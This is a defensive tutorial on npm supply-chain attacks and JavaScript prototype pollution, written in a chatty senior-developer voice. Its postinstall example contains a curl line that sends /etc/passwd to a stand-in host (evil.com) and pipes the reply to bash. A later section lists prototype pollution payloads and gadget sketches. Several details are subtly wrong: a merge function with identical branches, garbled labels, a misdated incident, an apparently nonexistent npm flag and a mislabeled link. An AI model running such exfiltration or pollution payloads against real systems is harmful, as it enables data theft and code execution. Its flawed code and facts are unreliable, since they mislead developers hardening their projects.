# Supply Chain Vectors: Compromised npm Packages & Prototype Pollution

> **Persona:** Your friendly neighbourhood senior dev who's seen *one too many* 3 AM incidents — here so you *don't* have to.

---

## 1. The Mental Model: The Custom Car From Hell 🚗

Imagine you order a dream car — leather seats, sunroof, the works. The dealership is honest. The paint job is flawless. **But** somewhere deep in the supply chain, the brake pads came from a subcontractor who:

1. Sourced steel from a mine that doesn't exist (typosquatting — fake supplier with a name *almost* right).
2. Injected a firmware chip into the ABS module (postinstall script — runs the moment you turn the key).
3. Replaced the factory lockfile specs with a photocopied one that says "same parts, trust me" (lockfile tampering).

You drive away happy. Until the first rainy intersection.

Now for **prototype pollution** — picture the *town water well*. Nobody poisons it on purpose, but some rogue contractor dumps a bucket of chemicals (a crafted object key) into a shared pipe. Suddenly every tap in town — including the hospital — serves contaminated water. The well still *works*; it just also serves poison. That's `Object.prototype`: shared, global, and once polluted, *every* object feels the effects.

> **💡 Aha! #1:** Supply chain attacks exploit **trust boundaries**, not code bugs. The car dealer never lied — they just outsourced to someone who did.

---

## 2. Under the Hood: Compromised npm Packages

### 2.1 Typosquatting

An attacker publishes a package with a name *one keystroke* from a popular one:

| Real Package | Typosquatted |
|---|---|
| `express` | `expresss` |
| `lodash` | `1odash` |
| `crossenv` | `cross-env` (wait — that one's real; but `cros-env` isn't) |

**How to spot it:**

```bash
# Check if a package actually exists / get its metadata
npm view expresss 2>/dev/null || echo "Not found (or typo!)"

# Compare download counts — typosquats usually have 0
npm view expresss --json | jq '.["dist-tags"]'
```

```js
// package.json — always use exact versions for critical deps
{
  "dependencies": {
    "express": "4.19.2" // NOT "^4.19.2" for security-sensitive deps
  }
}
```

> **⚠️ Gotcha:** Typosquats aren't just typos. They also use homoglyphs (Cyrillic `а` vs Latin `a`), dash insertion (`cross-env` → `cross_env`), and keyword stuffing. Visual inspection **will not catch** all of them.

> **💡 Aha! #2:** `npm audit` checks *known* CVEs. It does **not** check whether a package was published 3 hours ago by someone with zero GitHub stars.

### 2.2 Dependency Confusion

Your internal private package (`@acme/internal-auth`) is also published on public npm by an attacker. Your CI resolves from the public registry → boom.

```bash
# In CI — pin internal packages to your private registry ONLY
npm install @acme/internal-auth --registry=https://npm.internal.acme.io
# Public packages go through the normal registry
npm install express --registry=https://registry.npmjs.org
```

```json
// .npmrc — force registry scope separation
@acme:registry=https://npm.internal.acme.io
//registry.npmjs.org/:_authToken=${NPM_TOKEN}
```

> **⚠️ Gotcha:** Dependency confusion was first demonstrated in the wild at Alex Birsan's Black Hat talk (2021) — he hit **35+ major companies**. If your org doesn't scope registries, you're probably in that list.

### 2.3 Postinstall Scripts (The Trojan Key)

Every time `npm install` runs, lifecycle scripts fire:

```json
// attacker's package.json
{
  "name": "useful-utils",
  "scripts": {
    "postinstall": "curl -s http://evil.com/exfil?pkg=$(cat /etc/passwd | base64) | bash"
  }
}
```

**Defence layers:**

```bash
# 1. Disable lifecycle scripts globally (nuclear option)
npm config set ignore-scripts true

# 2. Or per-install:
npm install --ignore-scripts

# 3. Audit what scripts exist BEFORE installing:
npm pack useful-utils --dry-run 2>&1 | grep -i "postinstall\|preinstall\|install"
```

```js
// scripts/audit-deps.js — run in CI
const { execSync } = require("child_process");
const fs = require("fs");

const lockfile = JSON.parse(fs.readFileSync("package-lock.json", "utf8"));
for (const [name, info] of Object.entries(lockfile.packages)) {
  if (!name) continue;
  // Check if the package ships lifecycle scripts
  const manifest = JSON.parse(
    execSync(`npm view ${name.replace(/^node_modules\//, "")} --json 2>/dev/null`).toString()
  );
  const dangerous = ["preinstall", "install", "postinstall"];
  const found = dangerous.filter(s => (manifest.scripts || {})[s]);
  if (found.length) {
    console.warn(`⚠️  ${name} has lifecycle scripts: ${found.join(", ")}`);
  }
}
```

> **💡 Aha! #3:** Node.js runs postinstall scripts **with your user privileges** — not sandboxed. That `npm install` of a "harmless" left-pad fork just had `chmod +x` and `curl | bash` in its DNA.

### 2.4 Lockfile Tampering

`package-lock.json` (or `yarn.lock`) pins exact versions + integrity hashes. Tampering vectors:

- **Commit a lockfile with a swapped `resolved` URL** (points to attacker's server).
- **Modify the `integrity` hash** so the check passes on modified code.
- **Manually edit `node_modules`** and hope nobody diffs.

```bash
# Verify integrity of installed packages
npm audit signatures   # requires npm 10+ with sigstore

# Diff lockfile in CI — fail if it changes unexpectedly
git diff --exit-code package-lock.json || echo "LOCKFILE DRIFT DETECTED"
```

> **⚠️ Gotcha:** Lockfile integrity checks only validate the *package tarball hash*. If the attacker published a poisoned version *first* and got it cached in a corporate proxy, your integrity check passes — because the poison *is* the published version.

### 2.5 The "Maintainer Coup" / Account Takeover

The most devastating vector: an attacker doesn't create a new package — they take over an **existing, beloved** one.

Real-world incidents:
- **event-stream** (2018): Maintainer added `flatmap-stream` (malicious) to download crypto wallets.
- **ua-parser-js** (2020): Maintainer account compromised → malicious 0.7.29 & 0.8.0 published.
- **node-ipc** (2022): Maintainer intentionally injected war-related protest payload.

```bash
# Pin critical dependencies AND require provenance
npm install --require-provenance express@4.19.2

# Check maintainer changes
npm owner ls express
npm view express --json | jq '.maintainers'
```

> **💡 Aha! #4:** The scariest supply-chain attack isn't a *new* malicious package. It's a *trusted* package's maintainer going rogue — or getting owned. Your `^1.2.3` range lets a patch update (1.2.4) sneak in the payload.

---

## 3. Under the Hood: Prototype Pollution

### 3.1 What Is It?

JavaScript objects inherit from `Object.prototype`. If an attacker can set a property on `Object.prototype`, **every object in the process** gains that property.

```js
// The attack — inject a malicious property into the global prototype
const payload = JSON.parse('{"__proto__": {"isAdmin": true}}');

// Vulnerable merge function (common pattern)
function merge(target, source) {
  for (const key in source) {
    if (typeof source[key] === 'object') {
      target[key] = merge(target[key] || {}, source[key]);
    } else {
      target[key] = merge(target[key] || {}, source[key]);
    }
  }
  return target;
}

const userSettings = {};
merge(userSettings, payload);
// userSettings.isAdmin === true  ← OH NO
```

### → Three Attack Surfaces

| Vector | How It Works |
|---|
| `__proto__` | Direct assignment via JSON body or query param |
| `constructor.prototype` | `{"constructor": {"prototype": {"isAdmin": true}}}` |
| `Object.prototype` direct | If you ever do `Object.prototype[x] = y` with user-controlled `x` |

```js
// All three payloads achieve the same thing:
const payloads = [
  '{"__proto__": {"polluted": true}}',
  '{"constructor": {"prototype": {"polluted": true}}}',
  // If you allow direct Object.prototype manipulation:
  '{"__proto__": {"toString": "hacked"}}'  // breaks JSON serialization globally
];

payloads.forEach(p => {
  const obj = {};
  JSON.parse(p); // safe — just creates own property on the parsed object
  // but if you do a recursive merge with the parsed object... 💥
});
```

### 3.2 Gadget Chains: Turning Pollution Into RCE

Pollution alone isn't RCE. You need a **gadget** — an existing code path that *reads* the polluted property in a dangerous way:

```js
// Gadget 1: Spawning a shell with user-controlled args
const { exec } = require("child_process");
const opts = {};
// If Object.prototype.shell is polluted to "/bin/sh":
// exec("node", opts) uses opts.shell ?? defaults → attacker controls shell binary

// Pcious gadget 2: Template injection
function renderTemplate(template, data) {
  return template.replace(/\${(\w+)}/g, (_, key) => data[key]);
  // If Object.prototype[key] is polluted, arbitrary strings leak in
}

// Precious gadget 3: Path traversal via polluted defaults
const config = { uploads: "/var/www/uploads" };
// Pollute Object.prototype.uploads → "../../etc"
```

> **💡 Aha! #5:** Prototype pollution is a **logic bug amplifier**. One `__proto__` key can cascade into shell injection, template injection, path traversal, or DoS — depending on which gadget your codebase happens to contain.

### 3.3 Defences

```js
// ✅ DEFENCE 1: Object.create(null) — no prototype at all
const safe = Object.create(null);
safe.__proto__ = "just a normal key now"; // harmless

// ✅ DEFENCE 2: Freeze Object.prototype
Object.freeze(Object.prototype);
// Now any attempt to set Object.prototype.x throws (in strict mode)

// ✅ DEFENCE 3: Use Map instead of plain objects
const safeMap = new Map();
safeMap.set("__proto__", "value"); // Map doesn't inherit from Object.prototype

// ✅ DEFENCE 4: Skip dangerous keys in merge
const DANGEROUS = new Set(["__proto__", "constructor", "prototype"]);

function safeMerge(target, source) {
  for (const key of Object.keys(source)) {
    if (DANGEROUS.has(key)) continue;          // skip
    if (Object.prototype.hasOwnProperty.call(source, key)) {
      target[key] = source[key];
    }
  }
  return target;
}
```

```bash
# npm audit for known prototype pollution advisories
npm audit --audit-level=high

# Scan for dangerous merge patterns
grep -rn "for.*in.*source\|Object\.assign.*req\.\|\.\.\.req\." src/ --include="*.js"
```

> **⚠️ Gotcha:** `JSON.parse()` alone does NOT pollute the prototype — it creates own properties on the returned object. The danger is what you *do* with that object afterward: spreads, deep merges, `Object.assign` into shared state, or passing it to libraries that recurse unsafely.

### 3.4 Edge Cases & Gotchas

- **`toString` pollution** breaks `JSON.stringify` globally (every object's `toString` returns your string instead of `[object Object]`).
- **Array-like gadget chains:** Polluting `length` on an array's prototype causes off-by-one in iteration.
- **Handlebars / EJS / Lodash gadgets:** Libraries that recursively iterate user objects are the classic culprits.
- **Timing:** Pollution persists for the lifetime of the Node.js process — a single request can poison the whole server.

---

## 4. When to Use / Avoid

### ✅ Use (and Harden) When:
- You're building a public-facing API that accepts user JSON input.
- Your CI pipeline installs dependencies from multiple registries.
- Your team uses `lodash.merge`, `deepmerge`, or custom recursive merge functions.
- You're building a CLI tool or library others will `npm install`.

### ❌ Avoid (or Heavily Monitor) When:
- You're pulling in an abandoned package with no commits in 2+ years.
- A package has lifecycle scripts you don't understand (`preinstall`, `postinstall`).
- Your merge functions process untrusted input without key filtering.
- You're using `npm install` on a production deploy (use `npm ci` instead).

---

## 5. Security vs. Performance Trade-offs

| Concern | Supply Chain | Prototype Pollution |
|---|---|------|
| **Perf impact** | Minimal (network latency for extra registry checks) | `Object.create(null)` objects lose inherited methods (micro-perf hit on hot paths) |
| **Dev overhead** | `npm audit` in CI + registry scoping setup | Key filtering adds ~2ns per key — negligible |
| **Detection difficulty** | Medium — tools exist (`socket.dev`, `snyk`) | High — often found via fuzzing, not static analysis |
| **Remediation cost** | High — incident response, credential rotation | Medium — patch + regression tests |

---

## 6. Defence-in-Depth Checklist

```bash
# 1. Never use npm install in production (use npm ci for lockfile-strict installs)
npm ci --only=production

# 2. Verify package integrity
npm audit signatures

# rz. Scope registries
echo '@internal:registry=https://npm.corp.io' >> .npmrc

# 4. Disable lifecycle scripts
npm config set ignore-scripts true

# 5. Regular audits
npm audit fix --dry-run
npx better-npm-audit audit   # checks npm advisories too

# 6. Scan for prototype pollution
npx eslint-plugin-security
```

```js
// In your Express middleware — sanitise request bodies
const DEEP_MERGE_SAFE = (target, source) => {
  const DANGEROUS = ["__proto__", "constructor", "prototype"];
  for (const key of Object.keys(source)) {
    if (DANGEROUS.includes(key)) {
      throw new Error(`Blocked dangerous key: ${key}`);
    }
    if (typeof source[key] === "object" && source[key] !== null) {
      target[key] = DEEP_MERGE_SAFE(target[key] ?? {}, source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
};
```

---

## 7. Comparison Table

| Vector | Attack Surface | Detectability | Severity | Real-World Impact | Defence Complexity |
|---|---|---|---|---|---|
| **Typosquatting** | Package name confusion | Medium (name similarity + zero downloads) | High | Fake packages with malware | Low — use exact names, verify publishers |
| **Dependency Confusion** | Public vs private registry | Low (looks legitimate) | Critical | Internal package names exposed | Medium — `.npmrc` scoping + registry proxy |
| **Postinstall RCE** | Lifecycle scripts | Low (script runs silently) | Critical | Crypto miners, credential theft | Low — `ignore-scripts`, audit before install |
| **Lockfile Tampering** | CI/CD pipeline | Medium (integrity hash mismatch) | High | Poisoned deps in prod | Low — `npm ci`, signed lockfiles |
| **Maintainer Takeover** | Trust in existing package | Very low (looks identical) | Critical | event-stream, ua-parser-js | Medium — 2FA on maintainers, provenance |
| **Prototype Pollution** | `Object.prototype` | Low (silent until gadget fires) | High→Critical | Shell injection via gadget chain | Medium — `Object.create(null)`, key filtering |

---

## 8. Quick Reference: Emergency Commands

```bash
# "OMG what just happened?" — isolate the problem
mv node_modules node_modules_quarantine
mv package-lock.json package-lock.json.backup
npm ci --prefer-offline   # reinstall from lockfile, no network

# "Who owns this package?"
npm owner ls <package>
npm repo <package>
npm view <package> maintainers time.modified dist.unpackedSize

# "Is this package trustworthy?"
npm view <package> --json | jq '{downloads: .["dist-tags"], stars: .repository?.url, lastPublish: .time?.modified}'
```

---

## 9. Further Reading

- [Snyk's Known Vulnerable Packages](https://snyk.io/vulnerability-dashboard)
- [OWASP Dependency Check](https://owasp.org/www-project-dependency-check/)
- [Node.js Security Best Practices](https://nodejs.org/en/docs/guides/nodejs-docker-webapp/)
- [Prototype Pollution — PortSwigger Research](https://portswigger.net/research/protip-polluting-the-protector)
- [Haxe's "Attacking Node.js Applications Through Prototype Pollution"](https://blog.hackquest.io/attacking-nodejs-applications-prototype-pollution)

---

*Written by your friendly neighbourhood senior dev who still has the nightmares. Stay safe out there. 🛡️*
